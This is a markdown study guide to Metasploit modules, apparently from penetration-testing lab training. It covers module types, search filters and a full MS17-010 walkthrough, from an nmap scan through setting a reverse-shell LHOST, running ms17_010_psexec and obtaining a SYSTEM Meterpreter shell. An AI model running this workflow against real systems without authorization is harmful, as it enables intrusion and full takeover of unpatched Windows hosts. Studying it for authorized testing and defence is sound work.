# Modules

## 1. Important Rule
* Metasploit modules are ready-made scripts (Proof-of-Concepts / PoCs) tested in real environments.
* If an exploit fails, it does **not** always mean the target is safe. It only means *that* module didn't work—you may need to tweak options or try a manual approach.

---

## 2. Module Naming Format
Every module follows this structure:
`<No.> <type>/<os>/<service>/<name>`

Example: `794   exploit/windows/ftp/scriptftp_list`

* **No. (Index Number):** A short number shown in search results. You can type `use 0` instead of the full path.
* **Type:** What the module does (7 main types):
  * `auxiliary` — Scanning, fuzzing, sniffing, and helper tools (no shell).
  * `exploits` — Takes advantage of a bug to deliver a payload.
  * `post` — Used *after* getting inside (gather info, pivot, etc.).
  * `payloads` — Code that runs on the target and gives you a shell/connection back.
  * `encoders` — Keeps payloads intact / changes how they look.
  * `nops` — Padding bytes (No Operation) to keep payload size consistent.
  * `plugins` — Extra scripts/add-ons inside `msfconsole`.
  *(Note: You can only directly run `use <no.>` on **Auxiliary**, **Exploits**, and **Post** modules.)*
* **OS:** Target operating system (e.g., `windows`, `linux`).
* **Service:** Vulnerable service (e.g., `smb`, `ftp`, `http`).
* **Name:** Specific attack or vulnerability name.

---

## 3. Searching for Modules
Use the `search` command with keywords and filters:

* **Basic search:** `search eternalromance`
* **Filter by type:** `search eternalromance type:exploit`
* **Advanced search:** `search type:exploit platform:windows cve:2021 rank:excellent microsoft`

Common filters: `cve:`, `platform:`, `type:`, `rank:`, `port:`, `check:`, and `-s` (sort).

---

## 4. Basic Exploitation Workflow (MS17-010 Example)

1. **Scan the target (Nmap):**
   `nmap -sV 10.10.10.40`
   *(Found port 445 SMB open on Windows 7.)*

2. **Search for the exploit:**
   `search ms17_010`

3. **Select the module:**
   `use 0` *(selects `exploit/windows/smb/ms17_010_psexec`)*

4. **Check details and required options:**
   * `info` — Read description, targets, and CVEs.
   * `options` (or `show options`) — Check what has `Required: yes`.

5. **Set your options:**
   * `set RHOSTS 10.10.10.40` — Sets target IP for this module only.
   * `setg RHOSTS 10.10.10.40` — Sets target IP **globally** until you close `msfconsole`.
   * `setg LHOST 10.10.14.15` — Sets your own (attacker) IP for reverse shells.

6. **Run the exploit:**
   `run` *(or `exploit`)*

7. **Interact with the shell:**
   * Inside `meterpreter >`, type `shell` to open Windows CMD.
   * Type `whoami` to verify access (e.g., `nt authority\system`).

---

## Quick Meterpreter Tip (Windows Paths)
* Windows uses `C:\Users\Administrator\Desktop` (not `/home`).
* In Meterpreter, use double backslashes `\\` or forward slashes `/`:
  * `ls C:\\Users\\Administrator\\Desktop`
  * `cd C:\\Users\\Administrator\\Desktop`
* If you see a timeout error, background the session (`bg`) and reconnect with a higher timeout:
  `sessions -i 1 --timeout 60`
